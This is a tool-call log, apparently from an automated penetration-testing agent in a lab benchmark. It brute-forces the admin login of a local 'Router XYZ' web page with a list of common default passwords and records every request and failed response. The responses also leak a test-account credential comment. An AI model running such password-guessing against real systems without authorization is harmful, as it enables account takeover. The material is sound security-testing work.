# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N2gWIfPOwrrABXSN7xmcGu6KTW
- **Identifier**: brute_admin_common

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form:
    password: '{{params(pw)}}'
    username: admin
fuzztag: true
headers: "User-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded"
https: auto
max-body-size: 500
max-requests: 12
method: POST
query: {}
redirect-times: 0
regexp-match: Wrong password|Redirecting|Dashboard
runtime_id: d5123641-8796-4f39-bcbc-9a6a5ebdd89c
timeout: 10
url: http://127.0.0.1:33068/login
variables:
    pw:
        - admin123
        - password
        - admin@123
        - "123456"
        - router
        - xyz
        - RouterXYZ
        - toor
        - root
        - changeme
        - administrator
        - P@ssw0rd
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 3168,
      "duration_ms": 217,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Wrong password|Redirecting|Dashboard",
      "regexp_match_count": 1,
      "regexp_matches": [
        "  70 |               \u003c/svg\u003e\n  71 |             \u003ch2 class=\"router-title\"\u003eRouter XYZ\u003c/h2\u003e\n  72 |             \n  73 \u003e                 \u003cdiv class=\"error-message\"\u003eWrong password.\u003c/div\u003e\n                                                   ^~~~~~~~~~~~~~~     \n  74 |             \n  75 |             \u003cform method=\"POST\" action=\"/login\"\u003e\n  76 |                 \u003cdiv class=\"form-group\"\u003e\n"
      ],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 32\r\n\r\npassword=admin123\u0026username=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 173,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sat, 05 Dec 2026 06:03:26 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nSet-Cookie: session=u8Wdc4vLH08nyPFXebXOjtdMHN2RUpHggx1zPlDTykI; Expires=Tue, 05 Jan 2027 06:03:26 GMT; HttpOnly; Path=/\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 3168\r\n\r\n\u003c!-- TODO: Delete the testing account (test:test). --\u003e \n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #1a1a1a;\n            color: white;\n        }\n        .container {\n            margin-top: 100px;\n        }\n        .form-group label {\n            color: white;\n        }\n        .btn-primary {\n            background-color: #ff4444;\n            border-color: #ff4444;\n        }\n        .btn-primary:hover {\n            background-color: #cc0000;\n            border-color: #cc0000;\n        }\n        .login-form {\n            max-width: 300px;\n            margin: auto;\n            text-align: center;\n            border: 1px solid #ff4444;\n            border-radius: 10px;\n            padding: 20px;\n            background-color: #333333;\n        }\n        .router-logo {\n            width: 100px;\n            margin-bottom: 20px;\n        }\n        .router-title {\n            font-size: 24px;\n            margin-bottom: 20px;\n        }\n        .error-message {\n            color: #ff4444;\n            margin-top: 10px;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"login-form\"\u003e\n            \u003csvg width=\"80\" height=\"80\" fill=\"currentColor\" class=\"bi bi-router router-logo\" viewBox=\"0 0 16 16\"\u003e\n                \u003cpath d=\"M5.525 3.025a3.5 3.5 0 0 1 4.95 0 .5.5 0 1 0 .707-.707 4.5 4.5 0 0 0-6.364 0 .5.5 0 0 0 .707.707\"/\u003e\n                \u003cpath d=\"M6.94 4.44a1.5 1.5 0 0 1 2.12 0 .5.5 0 0 0 .708-.708 2.5 2.5 0 0 0-3.536 0 .5.5 0 0 0 .707.707ZM2.5 11a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m4.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2.5.5a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m1.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2 0a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0\"/\u003e\n                \u003cpath d=\"M2.974 2.342a.5.5 0 1 0-.948.316L3.806 8H1.5A1.5 1.5 0 0 0 0 9.5v2A1.5 1.5 0 0 0 1.5 13H2a.5.5 0 0 0 .5.5h2A.5.5 0 0 0 5 13h6a.5.5 0 0 0 .5.5h2a.5.5 0 0 0 .5-.5h.5a1.5 1.5 0 0 0 1.5-1.5v-2A1.5 1.5 0 0 0 14.5 8h-2.306l1.78-5.342a.5.5 0 1 0-.948-.316L11.14 8H4.86zM14.5 9a.5.5 0 0 1 .5.5v2a.5.5 0 0 1-.5.5h-13a.5.5 0 0 1-.5-.5v-2a.5.5 0 0 1 .5-.5z\"/\u003e\n                \u003cpath d=\"M8.5 5.5a.5.5 0 1 1-1 0 .5.5 0 0 1 1 0\"/\u003e\n              \u003c/svg\u003e\n            \u003ch2 class=\"router-title\"\u003eRouter XYZ\u003c/h2\u003e\n            \n                \u003cdiv class=\"error-message\"\u003eWrong password.\u003c/div\u003e\n            \n            \u003cform method=\"POST\" action=\"/login\"\u003e\n                \u003cdiv class=\"form-group\"\u003e\n                    \u003clabel for=\"username\"\u003eUsername\u003c/label\u003e\n                    \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\" required\u003e\n                \u003c/div\u003e\n                \u003cdiv class=\"form-group\"\u003e\n                    \u003clabel for=\"password\"\u003ePassword\u003c/label\u003e\n                    \u003cinput type=\"password\" class=\"form-control\" id=\"password\" name=\"password\" required\u003e\n                \u003c/div\u003e\n                \u003cbutton type=\"submit\" class=\"btn btn-primary btn-block mt-3\"\u003eLogin\u003c/button\u003e\n            \u003c/form\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/temp/http-response-2804044928.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Sat, 05 Dec 2026 06:03:26 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nSet-Cookie: session=u8Wdc4vLH08nyPFXebXOjtdMHN2RUpHggx1zPlDTykI; Expires=Tue, 05 Jan 2027 06:03:26 GMT; HttpOnly; Path=/\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 3168\r\n\r\n\u003c!-- TODO: Delete the testing account (test:test). --\u003e \n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta n",
      "response_received": true,
      "response_size": 3534,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33068/login"
    },
    {
      "artifact_error": null,
      "body_size": 3168,
      "duration_ms": 201,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Wrong password|Redirecting|Dashboard",
      "regexp_match_count": 1,
      "regexp_matches": [
        "  70 |               \u003c/svg\u003e\n  71 |             \u003ch2 class=\"router-title\"\u003eRouter XYZ\u003c/h2\u003e\n  72 |             \n  73 \u003e                 \u003cdiv class=\"error-message\"\u003eWrong password.\u003c/div\u003e\n                                                   ^~~~~~~~~~~~~~~     \n  74 |             \n  75 |             \u003cform method=\"POST\" action=\"/login\"\u003e\n  76 |                 \u003cdiv class=\"form-group\"\u003e\n"
      ],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 32\r\n\r\npassword=password\u0026username=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 173,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sat, 05 Dec 2026 06:03:26 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nSet-Cookie: session=A9dta7SwvYmxkHOcY7vHg9k5pb55VWvcYxcXN3UHPNE; Expires=Tue, 05 Jan 2027 06:03:26 GMT; HttpOnly; Path=/\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 3168\r\n\r\n\u003c!-- TODO: Delete the testing account (test:test). --\u003e \n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #1a1a1a;\n            color: white;\n        }\n        .container {\n            margin-top: 100px;\n        }\n        .form-group label {\n            color: white;\n        }\n        .btn-primary {\n            background-color: #ff4444;\n            border-color: #ff4444;\n        }\n        .btn-primary:hover {\n            background-color: #cc0000;\n            border-color: #cc0000;\n        }\n        .login-form {\n            max-width: 300px;\n            margin: auto;\n            text-align: center;\n            border: 1px solid #ff4444;\n            border-radius: 10px;\n            padding: 20px;\n            background-color: #333333;\n        }\n        .router-logo {\n            width: 100px;\n            margin-bottom: 20px;\n        }\n        .router-title {\n            font-size: 24px;\n            margin-bottom: 20px;\n        }\n        .error-message {\n            color: #ff4444;\n            margin-top: 10px;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"login-form\"\u003e\n            \u003csvg width=\"80\" height=\"80\" fill=\"currentColor\" class=\"bi bi-router router-logo\" viewBox=\"0 0 16 16\"\u003e\n                \u003cpath d=\"M5.525 3.025a3.5 3.5 0 0 1 4.95 0 .5.5 0 1 0 .707-.707 4.5 4.5 0 0 0-6.364 0 .5.5 0 0 0 .707.707\"/\u003e\n                \u003cpath d=\"M6.94 4.44a1.5 1.5 0 0 1 2.12 0 .5.5 0 0 0 .708-.708 2.5 2.5 0 0 0-3.536 0 .5.5 0 0 0 .707.707ZM2.5 11a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m4.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2.5.5a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m1.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2 0a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0\"/\u003e\n                \u003cpath d=\"M2.974 2.342a.5.5 0 1 0-.948.316L3.806 8H1.5A1.5 1.5 0 0 0 0 9.5v2A1.5 1.5 0 0 0 1.5 13H2a.5.5 0 0 0 .5.5h2A.5.5 0 0 0 5 13h6a.5.5 0 0 0 .5.5h2a.5.5 0 0 0 .5-.5h.5a1.5 1.5 0 0 0 1.5-1.5v-2A1.5 1.5 0 0 0 14.5 8h-2.306l1.78-5.342a.5.5 0 1 0-.948-.316L11.14 8H4.86zM14.5 9a.5.5 0 0 1 .5.5v2a.5.5 0 0 1-.5.5h-13a.5.5 0 0 1-.5-.5v-2a.5.5 0 0 1 .5-.5z\"/\u003e\n                \u003cpath d=\"M8.5 5.5a.5.5 0 1 1-1 0 .5.5 0 0 1 1 0\"/\u003e\n              \u003c/svg\u003e\n            \u003ch2 class=\"router-title\"\u003eRouter XYZ\u003c/h2\u003e\n            \n                \u003cdiv class=\"error-message\"\u003eWrong password.\u003c/div\u003e\n            \n            \u003cform method=\"POST\" action=\"/login\"\u003e\n                \u003cdiv class=\"form-group\"\u003e\n                    \u003clabel for=\"username\"\u003eUsername\u003c/label\u003e\n                    \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\" required\u003e\n                \u003c/div\u003e\n                \u003cdiv class=\"form-group\"\u003e\n                    \u003clabel for=\"password\"\u003ePassword\u003c/label\u003e\n                    \u003cinput type=\"password\" class=\"form-control\" id=\"password\" name=\"password\" required\u003e\n                \u003c/div\u003e\n                \u003cbutton type=\"submit\" class=\"btn btn-primary btn-block mt-3\"\u003eLogin\u003c/button\u003e\n            \u003c/form\u003e\n        \u003c/div\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e\n\n",
      "response_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/temp/http-response-2452914963.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Sat, 05 Dec 2026 06:03:26 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nSet-Cookie: session=A9dta7SwvYmxkHOcY7vHg9k5pb55VWvcYxcXN3UHPNE; Expires=Tue, 05 Jan 2027 06:03:26 GMT; HttpOnly; Path=/\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 3168\r\n\r\n\u003c!-- TODO: Delete the testing account (test:test). --\u003e \n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta n",
      "response_received": true,
      "response_size": 3534,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33068/login"
    },
    {
      "artifact_error": null,
      "body_size": 3168,
      "duration_ms": 293,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/login",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "Wrong password|Redirecting|Dashboard",
      "regexp_match_count": 1,
      "regexp_matches": [
        "  70 |               \u003c/svg\u003e\n  71 |             \u003ch2 class=\"router-title\"\u003eRouter XYZ\u003c/h2\u003e\n  72 |             \n  73 \u003e                 \u003cdiv class=\"error-message\"\u003eWrong password.\u003c/div\u003e\n                                                   ^~~~~~~~~~~~~~~     \n  74 |             \n  75 |             \u003cform method=\"POST\" action=\"/login\"\u003e\n  76 |                 \u003cdiv class=\"form-group\"\u003e\n"
      ],
      "regexp_valid": true,
      "request": "POST /login HTTP/1.1\r\nHost: 127.0.0.1:33068\r\nUser-Agent: Mozilla/5.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 35\r\n\r\npassword=admin%40123\u0026username=admin",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 176,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Sat, 05 Dec 2026 06:03:26 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nSet-Cookie: session=LN3Q88R0FAHg28AIFDTY5kGmzTPpYh4jjuGphlYLTKw; Expires=Tue, 05 Jan 2027 06:03:26 GMT; HttpOnly; Path=/\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 3168\r\n\r\n\u003c!-- TODO: Delete the testing account (test:test). --\u003e \n\u003c!DOCTYPE html\u003e\n\u003chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\"\u003e\n    \u003ctitle\u003eLogin\u003c/title\u003e\n    \u003clink href=\"/static/css/bootstrap.min.css\" rel=\"stylesheet\"\u003e\n    \u003cstyle\u003e\n        body {\n            background-color: #1a1a1a;\n            color: white;\n        }\n        .container {\n            margin-top: 100px;\n        }\n        .form-group label {\n            color: white;\n        }\n        .btn-primary {\n            background-color: #ff4444;\n            border-color: #ff4444;\n        }\n        .btn-primary:hover {\n            background-color: #cc0000;\n            border-color: #cc0000;\n        }\n        .login-form {\n            max-width: 300px;\n            margin: auto;\n            text-align: center;\n            border: 1px solid #ff4444;\n            border-radius: 10px;\n            padding: 20px;\n            background-color: #333333;\n        }\n        .router-logo {\n            width: 100px;\n            margin-bottom: 20px;\n        }\n        .router-title {\n            font-size: 24px;\n            margin-bottom: 20px;\n        }\n        .error-message {\n            color: #ff4444;\n            margin-top: 10px;\n        }\n    \u003c/style\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003cdiv class=\"login-form\"\u003e\n            \u003csvg width=\"80\" height=\"80\" fill=\"currentColor\" class=\"bi bi-router router-logo\" viewBox=\"0 0 16 16\"\u003e\n                \u003cpath d=\"M5.525 3.025a3.5 3.5 0 0 1 4.95 0 .5.5 0 1 0 .707-.707 4.5 4.5 0 0 0-6.364 0 .5.5 0 0 0 .707.707\"/\u003e\n                \u003cpath d=\"M6.94 4.44a1.5 1.5 0 0 1 2.12 0 .5.5 0 0 0 .708-.708 2.5 2.5 0 0 0-3.536 0 .5.5 0 0 0 .707.707ZM2.5 11a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m4.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2.5.5a.5.5 0 1 1 0-1 .5.5 0 0 1 0 1m1.5-.5a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0m2 0a.5.5 0 1 0 1 0 .5.5 0 0 0-1 0\"/\u003e\n                \u003cpath d=\"M2.974 2.342a.5.5 0 1 0-.948.316L3.806 8H1.5A1.5 1.5 0 0 0 0 9.5v2A1.5 1.5 0 0 0 1.5 13H2a.5.5 0 0 0 .5.5h2A.5.5 0 0 0 5 13h6a.5.5 0 0 0 .5.5h2a.5.5 0 0 0 .5-.5h.5a1.5 1.5 0 0 0 1.5-1.5v-2A1.5 1.5 0 0 0 14.5 8h-2.306l1.78-5.342a.5.5 0 1 0-.948-.316L11.14 8H4.86zM14.5 9a.5.5 0 0 1 .5.5v2a.5.5 0 0 1-.5.5h-13a.5.5 0 0 1-.5-.5v-2a.5.5 0 0 1 .5-.5z\"/\u003

... [truncated 26302 tokens, 97874 bytes and 1024 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

chtml lang=\"en\"\u003e\n\u003chead\u003e\n    \u003cmeta charset=\"UTF-8\"\u003e\n    \u003cmeta n",
      "response_received": true,
      "response_size": 3534,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:33068/login"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/temp/http-results-786117623.txt",
  "request_completed_count": 12,
  "request_count": 12,
  "request_sent_count": 12,
  "response_received_count": 12,
  "status_code_distribution": {
    "200": 12
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 12 requests, concurrent=5 ===
[info] [2/12] http://127.0.0.1:33068/login -> status=200, body=3168 bytes, duration=201ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [4/12] http://127.0.0.1:33068/login -> status=200, body=3168 bytes, duration=220ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [1/12] http://127.0.0.1:33068/login -> status=200, body=3168 bytes, duration=217ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [5/12] http://127.0.0.1:33068/login -> status=200, body=3168 bytes, duration=274ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [3/12] http://127.0.0.1:33068/login -> status=200, body=3168 bytes, duration=293ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [7/12] http://127.0.0.1:33068/login -> status=200, body=3168 bytes, duration=205ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [6/12] http://127.0.0.1:33068/login -> status=200, body=3168 bytes, duration=231ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [8/12] http://127.0.0.1:33068/login -> status=200, body=3168 bytes, duration=242ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [9/12] http://127.0.0.1:33068/login -> status=200, body=3168 bytes, duration=250ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [10/12] http://127.0.0.1:33068/login -> status=200, body=3168 bytes, duration=247ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [12/12] http://127.0.0.1:33068/login -> status=200, body=3168 bytes, duration=185ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] [11/12] http://127.0.0.1:33068/login -> status=200, body=3168 bytes, duration=219ms, keyword=0, regexp=1 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/temp/http-results-786117623.txt
[info] === Batch Request Summary ===
Total: 12, Sent: 12, Responses: 12, Filtered: 0, Transport errors: 0
Status distribution: map[200:12]

--- Request #1 ---
URL: http://127.0.0.1:33068/login
Path: /login
HTTPS: false
Status: 200
Size: 3168 bytes
Duration: 217ms
request #1 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:33068
User-Agent: Mozilla/5.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 32

password=admin123&username=admin
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/temp/http-response-2804044928.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sat, 05 Dec 2026 06:03:26 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=u8Wdc4vLH08nyPFXebXOjtdMHN2RUpHggx1zPlDTykI; Expires=Tue, 05 Jan 2027 06:03:26 GMT; HttpOnly; Path=/
Content-Type: text/html; charset=utf-8
Content-Length: 3168

<!-- TODO: Delete the testing account (test:test). --> 
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta n
Regexp Match [Wrong password|Redirecting|Dashboard]:
  70 |               </svg>
  71 |             <h2 class="router-title">Router XYZ</h2>
  72 |             
  73 >                 <div class="error-message">Wrong password.</div>
                                                   ^~~~~~~~~~~~~~~     
  74 |             
  75 |             <form method="POST" action="/login">
  76 |                 <div class="form-group">


--- Request #2 ---
URL: http://127.0.0.1:33068/login
Path: /login
HTTPS: false
Status: 200
Size: 3168 bytes
Duration: 201ms
request #2 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:33068
User-Agent: Mozilla/5.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 32

password=password&username=admin
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/temp/http-response-2452914963.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sat, 05 Dec 2026 06:03:26 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=A9dta7SwvYmxkHOcY7vHg9k5pb55VWvcYxcXN3UHPNE; Expires=Tue, 05 Jan 2027 06:03:26 GMT; HttpOnly; Path=/
Content-Type: text/html; charset=utf-8
Content-Length: 3168

<!-- TODO: Delete the testing account (test:test). --> 
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta n
Regexp Match [Wrong password|Redirecting|Dashboard]:
  70 |               </svg>
  71 |             <h2 class="router-title">Router XYZ</h2>
  72 |             
  73 >                 <div class="error-message">Wrong password.</div>
                                                   ^~~~~~~~~~~~~~~     
  74 |             
  75 |             <form method="POST" action="/login">
  76 |                 <div class="form-group">


--- Request #3 ---
URL: http://127.0.0.1:33068/login
Path: /login
HTTPS: false
Status: 200
Size: 3168 bytes
Duration: 293ms
request #3 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:33068
User-Agent: Mozilla/5.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 35

password=admin%40123&username=admin
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/temp/http-response-1372656715.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sat, 05 Dec 2026 06:03:26 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=LN3Q88R0FAHg28AIFDTY5kGmzTPpYh4jjuGphlYLTKw; Expires=Tue, 05 Jan 2027 06:03:26 GMT; HttpOnly; Path=/
Content-Type: text/html; charset=utf-8
Content-Length: 3168

<!-- TODO: Delete the testing account (test:test). --> 
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta n
Regexp Match [Wrong password|Redirecting|Dashboard]:
  70 |               </svg>
  71 |             <h2 class="router-title">Router XYZ</h2>
  72 |             
  73 >                 <div class="error-message">Wrong password.</div>
                                                   ^~~~~~~~~~~~~~~     
  74 |             
  75 |             <form method="POST" action="/login">
  76 |                 <div class="form-group">


--- Request #4 ---
URL: http://127.0.0.1:33068/login
Path: /login
HTTPS: false
Status: 200
Size: 3168 bytes
Duration: 220ms
request #4 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:33068
User-Agent: Mozilla/5.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 30

password=123456&username=admin
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/temp/http-response-764763835.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sat, 05 Dec 2026 06:03:26 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=Lk9mnj7VazJwq9Kd2UNK5LpwgpGtYnMoAemd5MYZjAo; Expires=Tue, 05 Jan 2027 06:03:26 GMT; HttpOnly; Path=/
Content-Type: text/html; charset=utf-8
Content-Length: 3168

<!-- TODO: Delete the testing account (test:test). --> 
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta n
Regexp Match [Wrong password|Redirecting|Dashboard]:
  70 |               </svg>
  71 |             <h2 class="router-title">Router XYZ</h2>
  72 |             
  73 >                 <div class="error-message">Wrong password.</div>
                                                   ^~~~~~~~~~~~~~~     
  74 |             
  75 |             <form method="POST" action="/login">
  76 |                 <div class="form-group">


--- Request #5 ---
URL: http://127.0.0.1:33068/login
Path: /login
HTTPS: false
Status: 200
Size: 3168 bytes
Duration: 274ms
request #5 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:33068
User-Agent: Mozilla/5.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 30

password=router&username=admin
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/temp/http-response-4017362275.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sat, 05 Dec 2026 06:03:26 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=o1_6nkllYtKIDC7u_1RXc2bamoeJJRi6OmnZ66jNTh0; Expires=Tue, 05 Jan 2027 06:03:26 GMT; HttpOnly; Path=/
Content-Type: text/html; charset=utf-8
Content-Length: 3168

<!-- TODO: Delete the testing account (test:test). --> 
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta n
Regexp Match [Wrong password|Redirecting|Dashboard]:
  70 |               </svg>
  71 |             <h2 class="router-title">Router XYZ</h2>
  72 |             
  73 >                 <div class="error-message">Wrong password.</div>
                                                   ^~~~~~~~~~~~~~~     
  74 |             
  75 |             <form method="POST" action="/login">
  76 |                 <div class="form-group">


--- Request #6 ---
URL: http://127.0.0.1:33068/login
Path: /login
HTTPS: false
Status: 200
Size: 3168 bytes
Duration: 231ms
request #6 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:33068
User-Agent: Mozilla/5.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 27

password=xyz&username=admin
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-135425_pid1243553/temp/http-response-1203501019.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Sat, 05 Dec 2026 06:03:26 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=cOx81Qeht9nf-y6wMYJE8XjbFwTd1CNxzg6gwkqP4Xw; Expires=Tue, 05 Jan 2027 06:03:27 GMT; HttpOnly; Path=/
Content-Type: text/html; charset=utf-8
Content-Length: 3168

<!-- TODO: Delete the testing account (test:test). --> 
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta n
Regexp Match [Wrong password|Redirecting|Dashboard]:
  70 |               </svg>
  71 |             <h2 class="router-title">Router XYZ</h2>
  72 |             
